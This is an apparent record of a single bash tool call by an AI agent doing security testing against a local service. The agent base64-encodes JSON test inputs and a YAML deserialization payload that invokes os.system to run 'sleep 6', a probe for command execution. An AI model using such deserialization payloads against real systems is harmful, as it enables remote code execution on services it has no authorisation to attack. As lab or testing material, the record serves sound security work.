# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport base64, json\np1=json.dumps([{\"name\":\"AAA\",\"url\":\"http://127.0.0.1:32983/about\"}])\nprint('dict', base64.b64encode(p1.encode()).decode())\np2=json.dumps([{\"name\":\"BBB\",\"url\":\"http://example.com/\"}])\nprint('dict2', base64.b64encode(p2.encode()).decode())\nsleep_yaml='!!python/object/apply:os.system [\"sleep 6\"]'\nprint('yaml_sleep', base64.b64encode(sleep_yaml.encode()).decode())\nEOF"},"identifier":"gen_struct_payloads"}
```

